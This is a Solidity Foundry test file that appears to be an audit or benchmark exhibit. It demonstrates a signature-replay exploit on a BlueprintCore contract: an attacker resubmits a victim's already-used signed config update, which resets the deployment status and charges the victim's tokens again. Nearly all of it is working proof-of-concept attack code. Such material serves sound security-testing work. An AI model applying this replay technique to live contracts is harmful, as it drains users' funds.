// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_112_L11_r1 is ExhibitHarness {
    uint256 constant ALICE_PK = 0xA11CE;
    address alice;
    address bob = address(0xB0B);
    address privateWorker = address(0x1234);
    uint256 constant COST = 100e18;
    bytes32 pid;
    bytes32 reqId;
    bytes sig1;

    function exploit() internal override {
        alice = vm.addr(ALICE_PK);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup();
        _firstUpdateAndProof();
        _replay();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);

        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        pid = keccak256("private-project");
        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(
            pid,
            "proposal",
            privateWorker,
            "server",
            address(mockToken)
        );
    }

    function _firstUpdateAndProof() private {
        vm.prank(privateWorker);
        blueprint.submitProofOfDeployment(pid, reqId, "proof1");

        sig1 = _sign("config1");
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqId, "config1", sig1
        );

        vm.prank(privateWorker);
        blueprint.submitProofOfDeployment(pid, reqId, "proof2");
    }

    function _replay() private {
        uint256 beforeBal = mockToken.balanceOf(alice);
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, reqId, "config1", sig1
        );
        uint256 afterBal = mockToken.balanceOf(alice);

        (BlueprintCore.Status st, ) = blueprint.requestDeploymentStatus(reqId);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "status not reset");
        assertEq(beforeBal - afterBal, COST, "victim not charged");
    }

    function _sign(string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, config, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ALICE_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
